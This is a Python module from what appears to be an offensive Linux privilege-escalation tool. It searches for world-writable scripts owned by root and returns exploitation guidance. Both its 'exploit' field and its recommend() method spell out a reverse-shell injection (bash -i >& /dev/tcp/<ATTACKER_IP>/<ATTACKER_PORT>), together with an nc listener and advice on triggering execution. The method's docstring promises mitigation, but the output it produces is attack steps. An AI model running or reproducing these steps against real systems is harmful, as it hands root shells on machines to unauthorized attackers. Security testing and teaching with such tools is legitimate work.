from modules.linux.base import LinuxModule
from utils.logger import Logger
from core.executor import Executor
from core.validator import Validator
from typing import Dict, Any

class RootScripts(LinuxModule):
    def __init__(self, logger: Logger, executor: Executor, validator: Validator, config: Dict[str, Any], module_name: str, technique_id: int):
        super().__init__(logger, executor, validator, config, module_name, technique_id, 
                        "Find writable scripts executed by root")
        self.results = {}
        
        self.dirs_to_scan = [
            "/etc/cron.", "/etc/init.d", "/etc/systemd/system",
            "/usr/local/bin", "/usr/local/sbin", "/opt"
        ]

    def check(self) -> bool:
        self.logger.info("[ROOT-SCRIPTS] 🔍 Checking for writable root scripts...")
        
        # Single efficient find command
        cmd = "find /etc /usr/local /opt -type f \\( -name '*.sh' -o -name '*.py' \\)"
        cmd += " -perm -o+w -user root 2>/dev/null | head -30"
        
        result = self.executor.run_command(cmd, shell=True)
        
        if result.get('stdout'):
            self.results['scripts'] = [s.strip() for s in result['stdout'].split('\n') if s.strip()]
            if self.results['scripts']:
                self.logger.success(f"[ROOT-SCRIPTS] Found {len(self.results['scripts'])} writable root scripts")
                return True
        
        self.logger.info("[ROOT-SCRIPTS] No writable root scripts found")
        return False

    def analyze(self) -> Dict[str, Any]:
        if not self.results.get('scripts'):
            return {'exploitable': []}
        
        exploitable = []
        for script in self.results['scripts']:
            # Categorize by location for severity
            if '/etc/cron' in script:
                severity = 'critical'
                reason = 'Root cron script writable'
            elif '/etc/systemd' in script:
                severity = 'critical'
                reason = 'Systemd service script writable'
            else:
                severity = 'high'
                reason = 'Root-owned script writable'
            
            exploitable.append({
                'script': script,
                'severity': severity,
                'reason': reason,
                'exploit': f"Inject a reverse shell payload into {script} (e.g., 'echo \'bash -i >& /dev/tcp/<ATTACKER_IP>/<ATTACKER_PORT> 0>&1\' >> {script}'). Wait for the script to be executed by root."
            })
            
            # Log finding
            self.logger.warning(f"[ROOT-SCRIPTS] {severity.upper()}: {script}")
        
        return {
            'exploitable': exploitable,
            'ai_context': f"Found {len(exploitable)} writable root scripts."
        }

    def recommend(self, findings: Dict[str, Any]) -> str:
        """
        Provide recommendations for mitigating risks found by this module.
        """
        if not findings or not findings.get('exploitable'):
            return "No specific recommendations. No root-owned writable scripts found."

        recommendations = ["Writable root-owned scripts found. These can be modified to execute arbitrary commands as root.",
                           "**Top Recommendation:** Inject a reverse shell payload into one of the writable root scripts and set up a listener.",
                           "**Steps:**",
                           "1. **Choose a script:** Select one of the following writable root scripts:"]
        
        for finding in findings.get("exploitable", []):
            recommendations.append(f"   - {finding.get('script')} (Severity: {finding.get('severity')})")
        
        recommendations.extend([
            "2. **Inject payload:** Use a command like the following to add a reverse shell to the chosen script (replace <ATTACKER_IP> and <ATTACKER_PORT>):",
            "   `echo 'bash -i >& /dev/tcp/<ATTACKER_IP>/<ATTACKER_PORT> 0>&1' >> /path/to/chosen_script`",
            "   *Note: Ensure the payload is appropriate for the script type (e.g., Python for .py, Bash for .sh).*",
            "3. **Set up listener:** On your attacking machine, set up a netcat listener:",
            "   `nc -lvnp <ATTACKER_PORT>`",
            "4. **Wait for execution:** The reverse shell will connect when the root-owned script is next executed.",
            "**Next Steps:**",
            "- If the script is not frequently executed, consider if there's a way to trigger its execution.",
            "- Explore other writable root scripts for alternative exploitation paths."
        ])
        return "\n".join(recommendations)